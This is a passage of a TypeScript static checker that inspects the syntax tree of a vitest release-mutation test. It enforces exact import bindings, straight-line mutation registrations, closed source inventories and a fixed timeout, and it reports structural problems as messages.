        otherNpmWorkflowReferences++;
      }
    }
    ts.forEachChild(node, visitRuntimeBindings);
  };
  visitRuntimeBindings(sourceFile);
  if (exactVitestImportDeclarations !== 1 || otherVitestImportDeclarations !== 0) {
    problems.push(
      `release mutation matrix requires one exact describe/expect/it vitest import declaration and no other vitest imports; found exact ${exactVitestImportDeclarations}, other ${otherVitestImportDeclarations}`
    );
  }
  if (
    directVitestDescribeImports !== 1 ||
    directVitestExpectImports !== 1 ||
    directVitestItImports !== 1 ||
    otherDescribeBindings !== 0 ||
    otherExpectBindings !== 0 ||
    otherItBindings !== 0
  ) {
    problems.push(
      `release mutation matrix must bind describe/expect/it to one exact unaliased vitest import with no runtime shadows; found direct ${directVitestDescribeImports}/${directVitestExpectImports}/${directVitestItImports}, other ${otherDescribeBindings}/${otherExpectBindings}/${otherItBindings}`
    );
  }
  if (directReleaseMutationPlanImports !== 1 || otherReleaseMutationPlanBindings !== 0) {
    problems.push(
      `release mutation matrix must bind ReleaseMutationPlan to one exact unaliased test-support import with no runtime shadows; found direct ${directReleaseMutationPlanImports}, other ${otherReleaseMutationPlanBindings}`
    );
  }
  if (exactReleasePlanImportDeclarations !== 1 || otherReleasePlanImportDeclarations !== 0) {
    problems.push(
      `release mutation matrix requires one exact ReleaseMutationPlan import declaration and no other release-plan imports; found exact ${exactReleasePlanImportDeclarations}, other ${otherReleasePlanImportDeclarations}`
    );
  }
  if (exactExplosiveReleasePlanExtensions !== 1) {
    problems.push(
      `release mutation matrix must retain exactly one reviewed ExplosiveDiagnosticsPlan heritage use; found ${exactExplosiveReleasePlanExtensions}`
    );
  }
  if (directRegistryEvaluatorDeclarations > 1 || otherRegistryEvaluatorBindings !== 0) {
    problems.push(
      `release mutation registry evaluator must have at most one top-level function declaration and no other runtime bindings; found direct ${directRegistryEvaluatorDeclarations}, other ${otherRegistryEvaluatorBindings}`
    );
  }
  if (registryEvaluatorAliasInitializers !== 0) {
    problems.push(
      `release mutation registry evaluator must not have alias initializers; found ${registryEvaluatorAliasInitializers}`
    );
  }
  if (registryEvaluatorWrites !== 0) {
    problems.push(
      `release mutation registry evaluator binding must never be reassigned; found ${registryEvaluatorWrites} write(s)`
    );
  }
  if (otherRegistryEvaluatorReferences !== 0) {
    problems.push(
      `release mutation registry evaluator may only be called directly or occupy the exact execute adapter slot; found ${otherRegistryEvaluatorReferences} other reference(s)`
    );
  }
  // The raw-run adapter delegates to this step-object detector, so both bindings remain immutable trust anchors.
  if (directRegistryStepDeclarations > 1 || otherRegistryStepBindings !== 0) {
    problems.push(
      `release mutation registry step oracle must have at most one top-level function declaration and no other runtime bindings; found direct ${directRegistryStepDeclarations}, other ${otherRegistryStepBindings}`
    );
  }
  if (registryStepAliasInitializers !== 0) {
    problems.push(
      `release mutation registry step oracle must not have alias initializers; found ${registryStepAliasInitializers}`
    );
  }
  if (registryStepWrites !== 0) {
    problems.push(
      `release mutation registry step oracle binding must never be reassigned; found ${registryStepWrites} write(s)`
    );
  }
  if (otherRegistryStepReferences !== 0) {
    problems.push(
      `release mutation registry step detector may only be called directly by its protected trust chain; found ${otherRegistryStepReferences} other reference(s)`
    );
  }
  if (directRegistryRunDeclarations > 1 || otherRegistryRunBindings !== 0) {
    problems.push(
      `release mutation registry run adapter must have at most one top-level function declaration and no other runtime bindings; found direct ${directRegistryRunDeclarations}, other ${otherRegistryRunBindings}`
    );
  }
  if (registryRunAliasInitializers !== 0) {
    problems.push(
      `release mutation registry run adapter must not have alias initializers; found ${registryRunAliasInitializers}`
    );
  }
  if (registryRunWrites !== 0) {
    problems.push(
      `release mutation registry run adapter binding must never be reassigned; found ${registryRunWrites} write(s)`
    );
  }
  if (otherRegistryRunReferences !== 0) {
    problems.push(
      `release mutation registry run adapter may only be called directly or occupy the exact execute adapter slot; found ${otherRegistryRunReferences} other reference(s)`
    );
  }
  if (directNpmContractDeclarations > 1 || otherNpmContractBindings !== 0) {
    problems.push(
      `release mutation npm contract adapter must have at most one top-level function declaration and no other runtime bindings; found direct ${directNpmContractDeclarations}, other ${otherNpmContractBindings}`
    );
  }
  if (npmContractAliasInitializers !== 0) {
    problems.push(
      `release mutation npm contract adapter must not have alias initializers; found ${npmContractAliasInitializers}`
    );
  }
  if (npmContractWrites !== 0) {
    problems.push(
      `release mutation npm contract adapter binding must never be reassigned; found ${npmContractWrites} write(s)`
    );
  }
  if (otherNpmContractReferences !== 0) {
    problems.push(
      `release mutation npm contract adapter may only be called directly or occupy the exact execute adapter slot; found ${otherNpmContractReferences} other reference(s)`
    );
  }
  if (directNpmEvaluatorDeclarations > 1 || otherNpmEvaluatorBindings !== 0) {
    problems.push(
      `release mutation npm evaluator adapter must have at most one top-level function declaration and no other runtime bindings; found direct ${directNpmEvaluatorDeclarations}, other ${otherNpmEvaluatorBindings}`
    );
  }
  if (npmEvaluatorAliasInitializers !== 0) {
    problems.push(
      `release mutation npm evaluator adapter must not have alias initializers; found ${npmEvaluatorAliasInitializers}`
    );
  }
  if (npmEvaluatorWrites !== 0) {
    problems.push(
      `release mutation npm evaluator adapter binding must never be reassigned; found ${npmEvaluatorWrites} write(s)`
    );
  }
  if (otherNpmEvaluatorReferences !== 0) {
    problems.push(
      `release mutation npm evaluator adapter may only be called directly or occupy the exact execute adapter slot; found ${otherNpmEvaluatorReferences} other reference(s)`
    );
  }
  if (directNpmWorkflowDeclarations > 1 || otherNpmWorkflowBindings !== 0) {
    problems.push(
      `release mutation npm workflow adapter must have at most one top-level function declaration and no other runtime bindings; found direct ${directNpmWorkflowDeclarations}, other ${otherNpmWorkflowBindings}`
    );
  }
  if (npmWorkflowAliasInitializers !== 0) {
    problems.push(
      `release mutation npm workflow adapter must not have alias initializers; found ${npmWorkflowAliasInitializers}`
    );
  }
  if (npmWorkflowWrites !== 0) {
    problems.push(
      `release mutation npm workflow adapter binding must never be reassigned; found ${npmWorkflowWrites} write(s)`
    );
  }
  if (otherNpmWorkflowReferences !== 0) {
    problems.push(
      `release mutation npm workflow adapter may only be called directly or occupy the exact execute adapter slot; found ${otherNpmWorkflowReferences} other reference(s)`
    );
  }
  const matrixStartCount = mutationMatchCount(source, RELEASE_MUTATION_MATRIX_START);
  if (matrixStartCount !== 1) {
    return [`release mutation matrix start expected 1 occurrence, found ${matrixStartCount}`];
  }
  const matrixStart = source.indexOf(RELEASE_MUTATION_MATRIX_START);
  let callbackStart = -1;
  let callbackEnd = -1;
  let matrixCallback: ts.ArrowFunction | null = null;
  let matrixSuiteCallback: ts.ArrowFunction | null = null;
  let matrixRegistrationStart = -1;

  const locateMatrixCallback = (node: ts.Node): void => {
    const title = ts.isCallExpression(node) ? node.arguments[0] : undefined;
    if (
      ts.isCallExpression(node) &&
      ts.isIdentifier(node.expression) &&
      node.expression.text === "it" &&
      title !== undefined &&
      ts.isStringLiteral(title) &&
      title.text === RELEASE_MUTATION_MATRIX_TEST_TITLE
    ) {
      const callback = node.arguments[1];
      if (callback !== undefined && ts.isArrowFunction(callback) && ts.isBlock(callback.body)) {
        if (callbackStart !== -1) {
          problems.push("release mutation matrix test must have one exact callback");
        } else {
          callbackStart = callback.body.getStart(sourceFile);
          callbackEnd = callback.body.end;
          matrixCallback = callback;
          matrixRegistrationStart = node.getStart(sourceFile);

          const testStatement = ts.isExpressionStatement(node.parent) ? node.parent : null;
          const suiteBlock = testStatement !== null && ts.isBlock(testStatement.parent) ? testStatement.parent : null;
          const suiteCallback =
            suiteBlock !== null && ts.isArrowFunction(suiteBlock.parent) && suiteBlock.parent.body === suiteBlock
              ? suiteBlock.parent
              : null;
          const suiteCall =
            suiteCallback !== null &&
            ts.isCallExpression(suiteCallback.parent) &&
            suiteCallback.parent.arguments[1] === suiteCallback
              ? suiteCallback.parent
              : null;
          const suiteTitle = suiteCall?.arguments[0];
          const suiteStatement =
            suiteCall !== null && ts.isExpressionStatement(suiteCall.parent) ? suiteCall.parent : null;
          const timeout = node.arguments[2];
          const isDirectRegistration =
            callback.parameters.length === 0 &&
            callback.modifiers?.some((modifier) => modifier.kind === ts.SyntaxKind.AsyncKeyword) !== true &&
            node.arguments.length === 3 &&
            timeout !== undefined &&
            timeout.getText(sourceFile) === "330_000" &&
            node.questionDotToken === undefined &&
            testStatement !== null &&
            suiteBlock !== null &&
            suiteCallback !== null &&
            suiteCallback.parameters.length === 0 &&
            suiteCallback.modifiers?.some((modifier) => modifier.kind === ts.SyntaxKind.AsyncKeyword) !== true &&
            suiteCall !== null &&
            suiteCall.arguments.length === 2 &&
            suiteCall.questionDotToken === undefined &&
            ts.isIdentifier(suiteCall.expression) &&
            suiteCall.expression.text === "describe" &&
            suiteTitle !== undefined &&
            ts.isStringLiteral(suiteTitle) &&
            suiteTitle.text === RELEASE_MUTATION_MATRIX_SUITE_TITLE &&
            suiteStatement !== null &&
            suiteStatement.parent === sourceFile;
          if (isDirectRegistration && suiteCallback !== null) {
            matrixSuiteCallback = suiteCallback;
          } else {
            problems.push(
              "release mutation matrix must be one direct unskipped top-level describe/it registration with zero-argument block callbacks and the exact 330_000ms timeout"
            );
          }
        }
      } else {
        problems.push("release mutation matrix test must use one zero-argument block arrow callback");
      }
    }
    ts.forEachChild(node, locateMatrixCallback);
  };
  locateMatrixCallback(sourceFile);
  if (callbackStart === -1 || callbackEnd === -1 || matrixStart <= callbackStart || matrixStart >= callbackEnd) {
    problems.push("release mutation matrix start must sit inside its exact test callback");
    return problems;
  }

  let selfFirst = 0;
  let selfAll = 0;
  let projectFirst = 0;
  let projectAll = 0;
  let declarativeFirst = 0;
  let declarativeAll = 0;
  let declarativeSources = 0;
  let declarativeCases = 0;
  let declarativePlanBindings = 0;
  let releaseIntegrityAliasBindings = 0;
  let exactReleaseIntegrityAliasBindings = 0;
  const declarativePlanInventories: Array<{
    readonly total: number | null;
    readonly first: number | null;
    readonly all: number | null;
    readonly cases: number | null;
    readonly expectations: number | null;
    readonly roots: number | null;
    readonly dependencyOnly: number | null;
    readonly structurallyValid: boolean;
  }> = [];
  let outside = 0;
  let firstDefinitions = 0;
  let allDefinitions = 0;
  const nonStraightLineProjectCalls: string[] = [];
  const declarativeMutationIds = new Set<string>();
  const declarativeCaseIds = new Set<string>();
  const declarativeCaseRoots = new Set<string>();
  const declarativeExpectationIds = new Set<string>();
  const declarativeSourceHandles = new Set<string>();
  const declarativeMutationHandles = new Set<string>();
  const declarativeCaseDescriptors: ts.ObjectLiteralExpression[] = [];
  const declarativeSealCalls: ts.CallExpression[] = [];
  const declarativeExecuteCalls: ts.CallExpression[] = [];
  const declarativeExecuteThroughCalls: ts.CallExpression[] = [];
  const declarativeExecuteRemainingCalls: ts.CallExpression[] = [];
  const declarativePhaseReads: ts.PropertyAccessExpression[] = [];
  const declarativeCaseExecutionReads: ts.PropertyAccessExpression[] = [];
  const declarativeExpectationExecutionReads: ts.PropertyAccessExpression[] = [];
  type DeclarativeInvocationKind =
    | "fixture.text"
    | "fixture.throw"
    | "npm.evaluator"
    | "npm.contract.release"
    | "npm.contract.integrity"
    | "npm.workflow"
    | "registry.evaluator"
    | "registry.step.run"
    | "registry.step.integrity";
  const declarativeInvocationKinds = new Set<DeclarativeInvocationKind>();
  const declarativeCaseExecutionProfiles: Array<{
    readonly root: string;
    readonly expectations: number;
  }> = [];
  let lastDeclarativeRegistrationEnd = -1;
  const nonStraightLineAncestor = (node: ts.Node): ts.Node | null => {
    const isWithin = (container: ts.Node): boolean =>
      node.getStart(sourceFile) >= container.getStart(sourceFile) && node.end <= container.end;
    let current: ts.Node | undefined = node.parent;
    while (current && !(current.getStart(sourceFile) === callbackStart && current.end === callbackEnd)) {
      const isOptionalChain = "questionDotToken" in current && current.questionDotToken !== undefined;
      if (
        (ts.isForStatement(current) && (current.initializer === undefined || !isWithin(current.initializer))) ||
        (ts.isForInStatement(current) && !isWithin(current.expression)) ||
        (ts.isForOfStatement(current) && !isWithin(current.expression)) ||
        ts.isWhileStatement(current) ||
        ts.isDoStatement(current) ||
        ts.isIfStatement(current) ||
        ts.isConditionalExpression(current) ||
        ts.isSwitchStatement(current) ||
        ts.isTryStatement(current) ||
        ts.isLabeledStatement(current) ||
        ts.isWithStatement(current) ||
        ts.isFunctionLike(current) ||
        ts.isClassDeclaration(current) ||
        ts.isClassExpression(current) ||
        (ts.isBindingElement(current) && current.initializer !== undefined && isWithin(current.initializer)) ||
        isOptionalChain ||
        (ts.isBinaryExpression(current) &&
          (current.operatorToken.kind === ts.SyntaxKind.AmpersandAmpersandToken ||
            current.operatorToken.kind === ts.SyntaxKind.BarBarToken ||
            current.operatorToken.kind === ts.SyntaxKind.QuestionQuestionToken ||
            current.operatorToken.kind === ts.SyntaxKind.AmpersandAmpersandEqualsToken ||
            current.operatorToken.kind === ts.SyntaxKind.BarBarEqualsToken ||
            current.operatorToken.kind === ts.SyntaxKind.QuestionQuestionEqualsToken))
      ) {
        return current;
      }
      current = current.parent;
    }
    return null;
  };
  const topLevelConstHandle = (call: ts.CallExpression): string | null => {
    const declaration = ts.isVariableDeclaration(call.parent) && call.parent.initializer === call ? call.parent : null;
    const declarationList =
      declaration !== null && ts.isVariableDeclarationList(declaration.parent) ? declaration.parent : null;
    const statement =
      declarationList !== null && ts.isVariableStatement(declarationList.parent) ? declarationList.parent : null;
    return declaration !== null &&
      ts.isIdentifier(declaration.name) &&
      declarationList !== null &&
      (declarationList.flags & ts.NodeFlags.Const) !== 0 &&
      statement !== null &&
      matrixCallback !== null &&
      statement.parent === matrixCallback.body
      ? declaration.name.text
      : null;
  };
  const visitCalls = (node: ts.Node): void => {
    if (ts.isImportDeclaration(node)) return;
    if (ts.isReturnStatement(node)) {
      let owner: ts.Node | undefined = node.parent;
      while (owner && !ts.isFunctionLike(owner)) owner = owner.parent;
      const start = node.getStart(sourceFile);
      if (owner === matrixCallback && start > callbackStart && node.end <= callbackEnd) {
        const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
        problems.push(
          `release mutation matrix callback must not return before all explicit cases execute at ${position.line + 1}:${position.character + 1}`
        );
      } else if (owner === matrixSuiteCallback && start < matrixRegistrationStart) {
        const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
        problems.push(
          `release mutation suite callback must not return before matrix registration at ${position.line + 1}:${position.character + 1}`
        );
      }
    }
    if (ts.isIdentifier(node)) {
      const start = node.getStart(sourceFile);
      if (node.text === "eval" || node.text === "Function") {
        const position = sourceFile.getLineAndCharacterOfPosition(start);
        problems.push(
          `release mutation matrix forbids dynamic code constructor ${node.text} at ${position.line + 1}:${position.character + 1}`
        );
      }
      if (node.text === "expect") {
        const parent = node.parent;
        const directExpect =
          ts.isCallExpression(parent) && parent.expression === node && parent.questionDotToken === undefined;
        const staticAccess =
          ts.isPropertyAccessExpression(parent) &&
          parent.expression === node &&
          parent.questionDotToken === undefined &&
          RELEASE_MUTATION_EXPECT_STATIC_METHODS.has(parent.name.text)
            ? parent
            : null;
        const directStaticExpect =
          staticAccess !== null &&
          ts.isCallExpression(staticAccess.parent) &&
          staticAccess.parent.expression === staticAccess &&
          staticAccess.parent.questionDotToken === undefined;
        if (!directExpect && !directStaticExpect) {
          const position = sourceFile.getLineAndCharacterOfPosition(start);
          problems.push(
            `release mutation matrix expect may only be one direct call or an allowlisted static matcher at ${position.line + 1}:${position.character + 1}`
          );
        }
        if (directExpect && start >= matrixStart && start < callbackEnd) {
          const nonStraightLine = nonStraightLineAncestor(parent);
          const reviewedNestedOwner =
            nonStraightLine !== null &&
            (ts.isForOfStatement(nonStraightLine) ||
              ts.isForStatement(nonStraightLine) ||
              ts.isTryStatement(nonStraightLine));
          if (nonStraightLine !== null && !reviewedNestedOwner) {
            const position = sourceFile.getLineAndCharacterOfPosition(start);
            problems.push(
              `release mutation matrix expect must be one straight-line matcher or belong to an exact shared loop, not nested under ${ts.SyntaxKind[nonStraightLine.kind]} at ${position.line + 1}:${position.character + 1}`
            );
          }
        }
      }
    }
    if (ts.isIdentifier(node) && (node.text === "replaceExactly" || node.text === "replaceAllExactly")) {
      const parent = node.parent;
      const isReviewedDefinition =
        ts.isFunctionDeclaration(parent) && parent.name === node && parent.parent === sourceFile;
      const isDirectCall = ts.isCallExpression(parent) && parent.expression === node;
      if (isReviewedDefinition) {
        if (node.text === "replaceAllExactly") allDefinitions++;
        else firstDefinitions++;
      }
      if (!isReviewedDefinition && !isDirectCall) {
        const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
        problems.push(
          `release mutation helper ${node.text} must be a direct call to its sole top-level definition at ${position.line + 1}:${position.character + 1}`
        );
      }
    }
    if (
      ts.isCallExpression(node) &&
      ts.isIdentifier(node.expression) &&
      (node.expression.text === "replaceExactly" || node.expression.text === "replaceAllExactly")
    ) {
      const start = node.getStart(sourceFile);
      const isAll = node.expression.text === "replaceAllExactly";
      if (start > callbackStart && start < matrixStart) {
        if (isAll) selfAll++;
        else selfFirst++;
      } else if (start >= matrixStart && start < callbackEnd) {
        if (isAll) projectAll++;
        else projectFirst++;
        const nonStraightLine = nonStraightLineAncestor(node);
        if (nonStraightLine !== null) {
          const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
          nonStraightLineProjectCalls.push(
            `release mutation project helper ${node.expression.text} must be one explicit straight-line case, not nested under ${ts.SyntaxKind[nonStraightLine.kind]} at ${position.line + 1}:${position.character + 1}`
          );
        }
      } else {
        outside++;
      }
    }
    if (ts.isIdentifier(node) && node.text === "releaseMutationPlan") {
      const start = node.getStart(sourceFile);
      if (start >= matrixStart && start < callbackEnd) {
        const parent = node.parent;
        const exactBinding = ts.isVariableDeclaration(parent) && parent.name === node;
        const exactReceiver =
          ts.isPropertyAccessExpression(parent) &&
          parent.expression === node &&
          parent.questionDotToken === undefined &&
          ts.isIdentifier(parent.name) &&
          (RELEASE_MUTATION_DECLARATIVE_METHODS.has(parent.name.text) ||
            RELEASE_MUTATION_DECLARATIVE_STATUS_PROPERTIES.has(parent.name.text));
        if (!exactBinding && !exactReceiver) {
          const position = sourceFile.getLineAndCharacterOfPosition(start);
          problems.push(
            `release mutation declarative releaseMutationPlan may only be its exact binding or the direct receiver of one closed member at ${position.line + 1}:${position.character + 1}`
          );
        }
      }
    }
    const releasePlanBindingCandidate =
      ts.isVariableDeclaration(node) && ts.isIdentifier(node.name) && node.name.text === "releaseMutationPlan";
    let declarativeMethod: string | null = null;
    if (ts.isPropertyAccessExpression(node) && ts.isIdentifier(node.name)) {
      declarativeMethod = node.name.text;
    } else if (
      ts.isElementAccessExpression(node) &&
      node.argumentExpression !== undefined &&
      (ts.isStringLiteral(node.argumentExpression) || ts.isNoSubstitutionTemplateLiteral(node.argumentExpression))
    ) {
      declarativeMethod = node.argumentExpression.text;
    }
    const declarativeAccessCandidate =
      declarativeMethod !== null && RELEASE_MUTATION_DECLARATIVE_METHODS.has(declarativeMethod);
    const declarativeStatusProperty =
      ts.isPropertyAccessExpression(node) &&
      ts.isIdentifier(node.name) &&
      RELEASE_MUTATION_DECLARATIVE_STATUS_PROPERTIES.has(node.name.text)
        ? node.name.text
        : null;
    const start =
      releasePlanBindingCandidate || declarativeAccessCandidate || declarativeStatusProperty !== null
        ? node.getStart(sourceFile)
        : -1;
    const inProjectMatrix = start >= matrixStart && start < callbackEnd;
    const nodeStart = node.getStart(sourceFile);
    if (
      nodeStart >= matrixStart &&
      nodeStart < callbackEnd &&
      ts.isVariableDeclaration(node) &&
      ts.isIdentifier(node.name) &&
      node.name.text === "releaseIntegrityText"
    ) {
      releaseIntegrityAliasBindings++;
      const declarationList = ts.isVariableDeclarationList(node.parent) ? node.parent : null;
      const statement =
        declarationList !== null && ts.isVariableStatement(declarationList.parent) ? declarationList.parent : null;
      const initializer = node.initializer;
      if (
        declarationList !== null &&
        (declarationList.flags & ts.NodeFlags.Const) !== 0 &&
        statement !== null &&
        matrixCallback !== null &&
        statement.parent === matrixCallback.body &&
        initializer !== undefined &&
        ts.isPropertyAccessExpression(initializer) &&
        initializer.questionDotToken === undefined &&
        ts.isIdentifier(initializer.expression) &&
        initializer.expression.text === "mcpbInputs" &&
        initializer.name.text === "integrity"
      ) {
        exactReleaseIntegrityAliasBindings++;
      }
    }
    if (
      inProjectMatrix &&
      ts.isVariableDeclaration(node) &&
      ts.isIdentifier(node.name) &&
      node.name.text === "releaseMutationPlan"
    ) {
      declarativePlanBindings++;
      const declarationList = ts.isVariableDeclarationList(node.parent) ? node.parent : null;
      const statement =
        declarationList !== null && ts.isVariableStatement(declarationList.parent) ? declarationList.parent : null;
      const initializer = node.initializer;
      const inventory =
        initializer !== undefined &&
        ts.isNewExpression(initializer) &&
        ts.isIdentifier(initializer.expression) &&
        initializer.expression.text === "ReleaseMutationPlan" &&
        initializer.arguments?.length === 1 &&
        initializer.arguments[0] !== undefined &&
        ts.isObjectLiteralExpression(initializer.arguments[0])
          ? initializer.arguments[0]
          : null;
      const inventoryValue = (name: string): number | null => {
        if (inventory === null) return null;
        const matches = inventory.properties.filter(
          (property): property is ts.PropertyAssignment =>
            ts.isPropertyAssignment(property) &&
            ((ts.isIdentifier(property.name) && property.name.text === name) ||
              (ts.isStringLiteral(property.name) && property.name.text === name))
        );
        const value = matches[0]?.initializer;
        if (matches.length !== 1 || value === undefined || !ts.isNumericLiteral(value)) return null;
        return Number(value.text);
      };
      const isConst = declarationList !== null && (declarationList.flags & ts.NodeFlags.Const) !== 0;
      const isTopLevel = statement !== null && matrixCallback !== null && statement.parent === matrixCallback.body;
      declarativePlanInventories.push({
        total: inventoryValue("total"),
        first: inventoryValue("first"),
        all: inventoryValue("all"),
        cases: inventoryValue("cases"),
        expectations: inventoryValue("expectations"),
        roots: inventoryValue("roots"),
        dependencyOnly: inventoryValue("dependencyOnly"),
        structurallyValid: isConst && isTopLevel && inventory !== null && inventory.properties.length === 7
      });
    }
    if (
      inProjectMatrix &&
      declarativeAccessCandidate &&
      (ts.isPropertyAccessExpression(node) || ts.isElementAccessExpression(node))
    ) {
      const parent = node.parent;
      const directCall =
        ts.isCallExpression(parent) && parent.expression === node && parent.questionDotToken === undefined;
      const exactReceiver = ts.isIdentifier(node.expression) && node.expression.text === "releaseMutationPlan";
      const exactProperty = ts.isPropertyAccessExpression(node) && node.questionDotToken === undefined;
      if (!directCall || !exactReceiver || !exactProperty) {
        const position = sourceFile.getLineAndCharacterOfPosition(start);
        problems.push(
          `release mutation declarative ${declarativeMethod} must be one direct property call on releaseMutationPlan at ${position.line + 1}:${position.character + 1}`
        );
      } else {
        const nonStraightLine = nonStraightLineAncestor(parent);
        if (nonStraightLine !== null) {
          const position = sourceFile.getLineAndCharacterOfPosition(start);
          problems.push(
            `release mutation declarative ${declarativeMethod} must be one explicit straight-line registration, not nested under ${ts.SyntaxKind[nonStraightLine.kind]} at ${position.line + 1}:${position.character + 1}`
          );
        }
        if (
          declarativeMethod === "seal" ||
          declarativeMethod === "execute" ||
          declarativeMethod === "executeThrough" ||
          declarativeMethod === "executeRemaining"
        ) {
          if (declarativeMethod === "seal" && parent.arguments.length !== 0) {
            const position = sourceFile.getLineAndCharacterOfPosition(start);
            problems.push(
              `release mutation declarative seal requires zero arguments at ${position.line + 1}:${position.character + 1}`
            );
          }
          if (declarativeMethod === "executeRemaining" && parent.arguments.length !== 0) {
            const position = sourceFile.getLineAndCharacterOfPosition(start);
            problems.push(
              `release mutation declarative executeRemaining requires zero arguments at ${position.line + 1}:${position.character + 1}`
            );
          }
          if (declarativeMethod === "seal") declarativeSealCalls.push(parent);
          else if (declarativeMethod === "execute") declarativeExecuteCalls.push(parent);
          else if (declarativeMethod === "executeThrough") declarativeExecuteThroughCalls.push(parent);
          else declarativeExecuteRemainingCalls.push(parent);
        } else if (declarativeMethod === "registerSource") {
          declarativeSources++;
          lastDeclarativeRegistrationEnd = Math.max(lastDeclarativeRegistrationEnd, parent.end);
          const id = parent.arguments[0];
          const value = parent.arguments[1];
          const handle = topLevelConstHandle(parent);
          const exactReleaseWorkflowFixtureValue =
            value !== undefined &&
            ts.isPropertyAccessExpression(value) &&
            value.questionDotToken === undefined &&
            ts.isIdentifier(value.expression) &&
            value.expression.text === "mcpbInputs" &&
            value.name.text === "release";
          if (
            parent.arguments.length !== 2 ||
            id === undefined ||
            !ts.isStringLiteral(id) ||
            value === undefined ||
            (!ts.isIdentifier(value) && !ts.isStringLiteral(value) && !exactReleaseWorkflowFixtureValue) ||
            handle === null
          ) {
            const position = sourceFile.getLineAndCharacterOfPosition(start);
            problems.push(
              `release mutation declarative registerSource requires one top-level const handle, literal id and passive identifier/string source value or the exact mcpbInputs.release binding at ${position.line + 1}:${position.character + 1}`
            );
          } else {
            if (
              id.text === "script.release-integrity" &&
              (handle !== "releaseIntegritySource" || !ts.isIdentifier(value) || value.text !== "releaseIntegrityText")
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
              problems.push(
                `release mutation declarative script.release-integrity source requires the exact releaseIntegritySource/releaseIntegrityText binding at ${position.line + 1}:${position.character + 1}`
              );
            }
            if (
              id.text === "workflow.registry-publish-step" &&
              (handle !== "registryPublishStepSource" || !ts.isIdentifier(value) || value.text !== "registryRun")
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
              problems.push(
                `release mutation declarative workflow.registry-publish-step source requires the exact registryPublishStepSource/registryRun binding at ${position.line + 1}:${position.character + 1}`
              );
            }
            if (
              id.text === "fixture.release-workflow" &&
              (handle !== "releaseWorkflowFixtureSource" || !exactReleaseWorkflowFixtureValue)
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
              problems.push(
                `release mutation declarative fixture.release-workflow source requires the exact releaseWorkflowFixtureSource/mcpbInputs.release binding at ${position.line + 1}:${position.character + 1}`
              );
            }
            if (
              id.text === "fragment.npm-provenance-audit-command" &&
              (handle !== "npmProvenanceAuditCommandSource" ||
                !ts.isIdentifier(value) ||
                value.text !== "NPM_PROVENANCE_AUDIT_COMMAND")
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
              problems.push(
                `release mutation declarative fragment.npm-provenance-audit-command source requires the exact npmProvenanceAuditCommandSource/NPM_PROVENANCE_AUDIT_COMMAND binding at ${position.line + 1}:${position.character + 1}`
              );
            }
            if (
              id.text === "fragment.npm-provenance-evaluator-command" &&
              (handle !== "npmProvenanceEvaluatorCommandSource" ||
                !ts.isIdentifier(value) ||
                value.text !== "NPM_PROVENANCE_EVALUATOR_COMMAND")
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
              problems.push(
                `release mutation declarative fragment.npm-provenance-evaluator-command source requires the exact npmProvenanceEvaluatorCommandSource/NPM_PROVENANCE_EVALUATOR_COMMAND binding at ${position.line + 1}:${position.character + 1}`
              );
            }
            if (
              id.text !== "script.release-integrity" &&
              id.text !== "workflow.registry-publish-step" &&
              id.text !== "fixture.release-workflow" &&
              id.text !== "fragment.npm-provenance-audit-command" &&
              id.text !== "fragment.npm-provenance-evaluator-command"
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
              problems.push(
                `release mutation declarative source ${id.text} is outside the closed source inventory at ${position.line + 1}:${position.character + 1}`
              );
            }
            if (declarativeSourceHandles.has(handle) || declarativeMutationHandles.has(handle)) {
              problems.push(`release mutation declarative duplicate handle binding ${handle}`);
            }
            declarativeSourceHandles.add(handle);
          }
        } else if (declarativeMethod === "registerMutation") {
          lastDeclarativeRegistrationEnd = Math.max(lastDeclarativeRegistrationEnd, parent.end);
          const id = parent.arguments[0];
          const descriptor = parent.arguments[1];
          const handle = topLevelConstHandle(parent);
          if (parent.arguments.length !== 2 || id === undefined || !ts.isStringLiteral(id) || handle === null) {
            const position = sourceFile.getLineAndCharacterOfPosition(start);
            problems.push(
              `release mutation declarative registerMutation requires one top-level const handle, literal id and object descriptor at ${position.line + 1}:${position.character + 1}`
            );
          } else {
            if (declarativeMutationIds.has(id.text)) {
              problems.push(`release mutation declarative duplicate mutation id ${id.text}`);
            }
            declarativeMutationIds.add(id.text);
            if (declarativeSourceHandles.has(handle) || declarativeMutationHandles.has(handle)) {
              problems.push(`release mutation declarative duplicate handle binding ${handle}`);
            }
            declarativeMutationHandles.add(handle);
          }
          if (descriptor === undefined || !ts.isObjectLiteralExpression(descriptor)) {
            const position = sourceFile.getLineAndCharacterOfPosition(start);
            problems.push(
              `release mutation declarative registerMutation requires one literal id and one object descriptor at ${position.line + 1}:${position.character + 1}`
            );
          } else {
            const descriptorProperty = (name: string): ts.PropertyAssignment[] =>
              descriptor.properties.filter(
                (property): property is ts.PropertyAssignment =>
                  ts.isPropertyAssignment(property) &&
                  ((ts.isIdentifier(property.name) && property.name.text === name) ||
                    (ts.isStringLiteral(property.name) && property.name.text === name))
              );
            const descriptorPropertyNames = descriptor.properties.map((property) => {
              if (!ts.isPropertyAssignment(property)) return null;
              if (ts.isIdentifier(property.name) || ts.isStringLiteral(property.name)) return property.name.text;
              return null;
            });
            const exactDescriptorFields = ["mode", "source", "needle", "replacement", "expectedOccurrences", "witness"];
            if (
              descriptorPropertyNames.some((name) => name === null) ||
              descriptorPropertyNames.length !== exactDescriptorFields.length ||
              new Set(descriptorPropertyNames).size !== descriptorPropertyNames.length ||
              !exactDescriptorFields.every((name) => descriptorPropertyNames.includes(name))
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(descriptor.getStart(sourceFile));
              problems.push(
                `release mutation declarative descriptor requires exact passive mode/source/needle/replacement/expectedOccurrences/witness fields at ${position.line + 1}:${position.character + 1}`
              );
            }
            const modeProperties = descriptorProperty("mode");
            const mode = modeProperties[0]?.initializer;
            if (
              modeProperties.length !== 1 ||
              mode === undefined ||
              !ts.isStringLiteral(mode) ||
              (mode.text !== "first" && mode.text !== "all")
            ) {
              const position = sourceFile.getLineAndCharacterOfPosition(start);
